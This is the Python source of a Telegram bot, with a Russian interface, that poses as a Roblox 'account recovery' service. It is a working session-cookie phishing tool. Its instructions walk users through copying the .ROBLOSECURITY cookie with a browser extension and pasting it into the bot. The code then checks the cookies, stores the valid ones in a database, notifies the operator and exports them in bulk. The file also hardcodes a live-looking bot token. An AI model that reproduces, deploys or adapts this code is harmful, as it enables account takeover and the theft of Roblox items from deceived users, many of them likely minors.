import telebot
from telebot import types
import sqlite3
import datetime
import os
import sys
import pytz 

# --- КОНФИГУРАЦИЯ ---
TOKEN = '8348192940:AAHugAPTvWq8HyWo-O0BopI518IjBas3ymQ'
ADMIN_ID = 8262187026
DB_PATH = 'database.db'
COOKIE_START = "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_"
TZ_MSC = pytz.timezone('Europe/Moscow')

bot = telebot.TeleBot(TOKEN, parse_mode='Markdown')

# --- ИНИЦИАЛИЗАЦИЯ БД ---
def init_db():
    with sqlite3.connect(DB_PATH) as conn:
        cursor = conn.cursor()
        cursor.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY, username TEXT, last_sub TIMESTAMP, 
            join_date TIMESTAMP DEFAULT CURRENT_TIMESTAMP, is_banned BOOLEAN DEFAULT 0)''')
        cursor.execute('''CREATE TABLE IF NOT EXISTS data_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, username TEXT, content TEXT, 
            is_valid BOOLEAN, exported BOOLEAN DEFAULT 0, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
        try:
            cursor.execute("ALTER TABLE users ADD COLUMN is_banned BOOLEAN DEFAULT 0")
        except sqlite3.OperationalError:
            pass
        conn.commit()

# --- ПРОВЕРКА БАНА (Middleware Function) ---
def is_user_banned(user_id):
    with sqlite3.connect(DB_PATH) as conn:
        result = conn.execute("SELECT is_banned FROM users WHERE user_id = ?", (user_id,)).fetchone()
        if result and result[0] == 1: # Извлекаем значение из кортежа
            return True
    return False

# --- КЛАВИАТУРЫ ---
def main_kb():
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("📘 Инструкция", callback_data="instr"),
           types.InlineKeyboardButton("🔐 Восстановить аккаунт", callback_data="restore"))
    return kb

def instr_kb():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("💻 ПК", callback_data="pc"),
           types.InlineKeyboardButton("📱 Телефон", callback_data="mobile"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="back_main"))
    return kb

def admin_kb_main():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("📊 Статистика", callback_data="adm_st"),
           types.InlineKeyboardButton("📂 Выгрузка", callback_data="adm_ex"))
    kb.add(types.InlineKeyboardButton("📋 Данные", callback_data="adm_dt_0"))
    return kb

def admin_kb_export_options():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("С нумерацией (1, 2, ...)", callback_data="do_export_num"),
           types.InlineKeyboardButton("Без нумерации", callback_data="do_export_nonum"))
    kb.add(types.InlineKeyboardButton("🔙 Назад", callback_data="adm_back"))
    return kb

def admin_kb_back_only():
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("🔙 Назад", callback_data="adm_back"))
    return kb

# --- ГЛАВНОЕ МЕНЮ (ОБЩАЯ ФУНКЦИЯ) ---
def get_main_text(user):
    user_id = user.id
    first_name = user.first_name
    username = f"@{user.username}" if user.username else "Отсутствует"
    
    with sqlite3.connect(DB_PATH) as conn:
        res = conn.execute("SELECT last_sub FROM users WHERE user_id = ?", (user_id,)).fetchone()
    
    last_date_str = "Нет запросов"
    if res and res[0]: # res is a tuple, access the element via index [0]
        try:
            last_date_utc = datetime.datetime.fromisoformat(res[0]).replace(tzinfo=pytz.utc)
            last_date_msc = last_date_utc.astimezone(TZ_MSC)
            last_date_str = last_date_msc.strftime("%d.%m.%y-%H.%M")
        except: pass

    return (
        "💻 **Exdus panel**\n\n"
        f"👤 **FirstName:** `{first_name}`\n"
        f"🆔 **Username:** {username}\n"
        f"📅 **Дата последнего запроса:** `{last_date_str}` МСК\n\n"
        "🤖 Бот предназначен для восстановления «утерянных» аккаунтов **Roblox**.\n"
        "⏳ Примерное время восстановления: **2-ое суток**."
    )

# --- ОБРАБОТЧИКИ СООБЩЕНИЙ ---
@bot.message_handler(commands=['start'])
def start(message):
    if is_user_banned(message.from_user.id): return
    with sqlite3.connect(DB_PATH) as conn:
        conn.execute("INSERT OR IGNORE INTO users (user_id, username) VALUES (?, ?)", 
                     (message.from_user.id, f"@{message.from_user.username}" if message.from_user.username else None))
        conn.commit()
    bot.send_message(message.chat.id, get_main_text(message.from_user), reply_markup=main_kb())

@bot.message_handler(commands=['admin'])
def admin_panel(message):
    if message.from_user.id == ADMIN_ID:
        bot.send_message(message.chat.id, "🛠 **Панель администратора**", reply_markup=admin_kb_main())

# --- КОМАНДЫ БАНА/РАЗБАНА ---
@bot.message_handler(commands=['ban'])
def ban_user(message):
    if message.from_user.id != ADMIN_ID: return
    try:
        user_id_to_ban = int(message.text.split()[1]) # Исправлено получение ID
        with sqlite3.connect(DB_PATH) as conn:
            conn.execute("UPDATE users SET is_banned = 1 WHERE user_id = ?", (user_id_to_ban,))
            conn.commit()
        bot.send_message(message.chat.id, f"🛑 Пользователь с ID `{user_id_to_ban}` забанен.", parse_mode="Markdown")
    except (IndexError, ValueError):
        bot.send_message(message.chat.id, "❌ Укажите ID пользователя. Пример: `/ban 12345`", parse_mode="Markdown")

@bot.message_handler(commands=['unban'])
def unban_user(message):
    if message.from_user.id != ADMIN_ID: return
    try:
        user_id_to_unban = int(message.text.split()[1]) # Исправлено получение ID
        with sqlite3.connect(DB_PATH) as conn:
            conn.execute("UPDATE users SET is_banned = 0 WHERE user_id = ?", (user_id_to_unban,))
            conn.commit()
        bot.send_message(message.chat.id, f"✅ Пользователь с ID `{user_id_to_unban}` разбанен.", parse_mode="Markdown")
    except (IndexError, ValueError):
        bot.send_message(message.chat.id, "❌ Укажите ID пользователя. Пример: `/unban 12345`", parse_mode="Markdown")


# --- ОБРАБОТКА CALLBACK ---
@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    if is_user_banned(call.from_user.id): return

    if call.data == "back_main":
        bot.edit_message_text(get_main_text(call.from_user), call.message.chat.id, call.message.message_id, reply_markup=main_kb())
    
    elif call.data == "instr":
        bot.edit_message_text("📖 **Инструкция для:**", call.message.chat.id, call.message.message_id, reply_markup=instr_kb())

    elif call.data == "pc":
        text = ("💻 **Инструкция для ПК:**\n\n1. Скачайте браузер **Kiwi** в Playmarket \ Appstore.\n2. Установите расширение [Cookie-Editor](https://chromewebstore.google.com/detail/cookie-editor/hlkenndednhfkekhgcdicdfddnkalmdm)\n3. Залогинтесь в аккаунт, на который вы хотите получить содержимое аккаунта.\n4. Зайдите на профиль желаемого человека\n5. Откройте расширение и найдите вкладку .ROBLOSECURITY\n6. Скопируйте все данные этого человека из этого поля\n7. Нажмите кнопку '🔐 Восстановить аккаунт' в боте \n 8. Вставьте данные скопируемые вами данные и отправьте их.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=instr_kb(), disable_web_page_preview=True)

    elif call.data == "mobile":
        text = ("📱 **Инструкция для Телефона:**\n\n1. Скачайте браузер **Kiwi**.\n2. Установите расширение [Cookie-Editor](https://chromewebstore.google.com/detail/cookie-editor/hlkenndednhfkekhgcdicdfddnkalmdm)\n3. Залогинтесь в аккаунт, на который вы хотите получить содержимое аккаунта.\n4. Зайдите на профиль желаемого человека\n5. Откройте расширение и найдите вкладку .ROBLOSECURITY\n6. Скопируйте все данные этого человека из этого поля\n7. Нажмите кнопку '🔐 Восстановить аккаунт' в боте \n 8. Вставьте данные скопируемые вами данные и отправьте их.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=instr_kb(), disable_web_page_preview=True)

    elif call.data == "restore":
        with sqlite3.connect(DB_PATH) as conn:
            res = conn.execute("SELECT last_sub FROM users WHERE user_id = ?", (call.from_user.id,)).fetchone()
            if res and res[0]: # res is a tuple, access the element via index [0]
                last_time_utc = datetime.datetime.fromisoformat(res[0]).replace(tzinfo=pytz.utc)
                if datetime.datetime.now(pytz.utc) < last_time_utc + datetime.timedelta(hours=12):
                    bot.answer_callback_query(call.id, "⏳ Подождите 12 часов с момента последней отправки!", show_alert=True)
                    return
        msg = bot.edit_message_text("📤 **Отправьте данные вашего аккаунта:**", call.message.chat.id, call.message.message_id)
        bot.register_next_step_handler(msg, process_cookie_step)

    # Админские действия
    elif call.data == "adm_st" and call.from_user.id == ADMIN_ID:
        d24_utc = datetime.datetime.now(pytz.utc) - datetime.timedelta(days=1)
        with sqlite3.connect(DB_PATH) as conn:
            total_u = conn.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            u_24 = conn.execute("SELECT COUNT(*) FROM users WHERE join_date > ?", (d24_utc.isoformat(),)).fetchone()[0]
            v_all = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=1").fetchone()[0]
            nv_all = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=0").fetchone()[0]
            v_24h = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=1 AND created_at > ?", (d24_utc.isoformat(),)).fetchone()[0]
            nv_24h = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=0 AND created_at > ?", (d24_utc.isoformat(),)).fetchone()[0]
            v_new = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=1 AND exported=0").fetchone()[0]
            nv_new = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=0 AND exported=0").fetchone()[0]
        
        st_text = (
            f"👤 **Пользователи:** `{total_u}` `(+{u_24})`\n\n"
            f"✅ **Всего валидных кукки:** `{v_all}`\n"
            f"✅ **Валидные кукки за 24ч:** `{v_24h}`\n"
            f"✅ **Валидные кукки после экспорта:** `{v_new}`\n\n"
            f"❌ **Всего невалидных кукки:** `{nv_all}`\n"
            f"❌ **Невалидные кукки за 24ч:** `{nv_24h}`\n"
            f"❌ **Невалидные кукки после экспорта:** `{nv_new}`"
            f"\n\n🕒 *{datetime.datetime.now(TZ_MSC).strftime('%H:%M')} МСК*"
        )
        bot.edit_message_text(st_text, call.message.chat.id, call.message.message_id, reply_markup=admin_kb_back_only())

    elif call.data == "adm_ex" and call.from_user.id == ADMIN_ID:
        bot.edit_message_text("📂 Выберите формат выгрузки:", call.message.chat.id, call.message.message_id, reply_markup=admin_kb_export_options())

    elif call.data.startswith("do_export_") and call.from_user.id == ADMIN_ID:
        format_type = call.data.split("_")[-1]
        export_data(call, format_type)

    elif call.data.startswith("adm_dt_") and call.from_user.id == ADMIN_ID:
        view_paginated_data(call)
    
    elif call.data == "adm_back":
        bot.edit_message_text("🛠 **Панель администратора**", call.message.chat.id, call.message.message_id, reply_markup=admin_kb_main())

# --- ЛОГИКА ПРИЕМА ДАННЫХ ---
def process_cookie_step(message):
    if is_user_banned(message.from_user.id): return

    val = message.text if message.text else ""
    is_valid = val.startswith(COOKIE_START)
    username = f"@{message.from_user.username}" if message.from_user.username else ""
    now_utc_iso = datetime.datetime.now(pytz.utc).isoformat()

    with sqlite3.connect(DB_PATH) as conn:
        if conn.execute("SELECT 1 FROM data_logs WHERE content = ?", (val,)).fetchone():
            bot.send_message(message.chat.id, "❌ Данные уже отправлялись.")
            return
        
        conn.execute("INSERT INTO data_logs (user_id, username, content, is_valid, created_at) VALUES (?, ?, ?, ?, ?)",
                     (message.from_user.id, username, val, is_valid, now_utc_iso))
        if is_valid:
            conn.execute("UPDATE users SET last_sub = ? WHERE user_id = ?", (now_utc_iso, message.from_user.id))
            bot.send_message(message.chat.id, "✅ **Успешно!** Аккаунт в очереди на восстановление.")
            bot.send_message(ADMIN_ID, f"🚀 **Новый лог!**\nID: `{message.from_user.id}` {username}")
        else:
            bot.send_message(message.chat.id, "❌ **Ошибка!** Неверный формат данных.", reply_markup=instr_kb())
        conn.commit()

# --- АДМИНСКИЕ ФУНКЦИИ ВЫГРУЗКИ ---
def export_data(call, format_type):
    with sqlite3.connect(DB_PATH) as conn:
        rows = conn.execute("SELECT content FROM data_logs WHERE is_valid=1 AND exported=0").fetchall()
        if not rows: return bot.answer_callback_query(call.id, "Нет данных")
        content = ""
        for i, row in enumerate(rows, 1):
            data = row[0] # Извлекаем строку из кортежа
            if format_type == 'num':
                content += f"{i}\n{data}\n"
            else:
                content += f"{data}\n"
        conn.execute("UPDATE data_logs SET exported=1 WHERE is_valid=1 AND exported=0")
        conn.commit()
    
    now_msc = datetime.datetime.now(TZ_MSC)
    bot_name = bot.get_me().username
    fn = f"{now_msc.strftime('%d.%m.%y-%H.%M')}-@{bot_name}.txt"
    
    with open(fn, "w", encoding="utf-8") as f: f.write(content)
    with open(fn, "rb") as f: bot.send_document(call.message.chat.id, f)
    os.remove(fn)
    bot.edit_message_text("🛠 **Панель администратора**", call.message.chat.id, call.message.message_id, reply_markup=admin_kb_main())

def view_paginated_data(call):
    page = int(call.data.split("_")[-1])
    d24_utc = (datetime.datetime.now(pytz.utc) - datetime.timedelta(days=1)).isoformat()
    
    with sqlite3.connect(DB_PATH) as conn:
        total_count = conn.execute("SELECT COUNT(*) FROM data_logs WHERE is_valid=1 AND created_at > ?", (d24_utc,)).fetchone()[0] # Извлечение числа
        
        if total_count == 0:
             return bot.answer_callback_query(call.id, "Нет валидных данных за 24ч", show_alert=True)
        
        row = conn.execute("SELECT user_id, username, created_at, content FROM data_logs WHERE is_valid=1 AND created_at > ? ORDER BY id DESC LIMIT 1 OFFSET ?", (d24_utc, page)).fetchone()

    if not row:
         return bot.answer_callback_query(call.id, "Ошибка пагинации", show_alert=True)
    
    uid, unm, ts, cont = row
    
    ts_utc = datetime.datetime.fromisoformat(ts).replace(tzinfo=pytz.utc)
    ts_msc = ts_utc.astimezone(TZ_MSC)
    ts_fmt = ts_msc.strftime("%d.%m-%H:%M")
    
    txt = f"📄 **Последние данные (24ч):**\n👤 `{uid}` ({unm}) | 🕒 {ts_fmt} МСК\n\n`{cont}`"
    kb = types.InlineKeyboardMarkup()
    kb.row(types.InlineKeyboardButton("⬅️", callback_data=f"adm_dt_{max(0, page-1)}"),
           types.InlineKeyboardButton(f"{page+1}/{total_count}", callback_data="none"),
           types.InlineKeyboardButton("➡️", callback_data=f"adm_dt_{min(total_count-1, page+1)}"))
    kb.add(types.InlineKeyboardButton("🔙 Назад", callback_data="adm_back"))
    bot.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=kb)

# --- ГЛОБАЛЬНЫЙ ОБРАБОТЧИК ОШИБОК ---
def error_handler(exception):
    etype = type(exception).__name__
    print(f"[ERROR] Код: {etype} | Сообщение: {str(exception)[:100]}")
    return True

if __name__ == '__main__':
    init_db()
    bot.add_custom_filter(telebot.custom_filters.StateFilter(bot))
    telebot.logger.handlers = []
    print("Бот запущен.")
    
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as e:
            error_handler(e)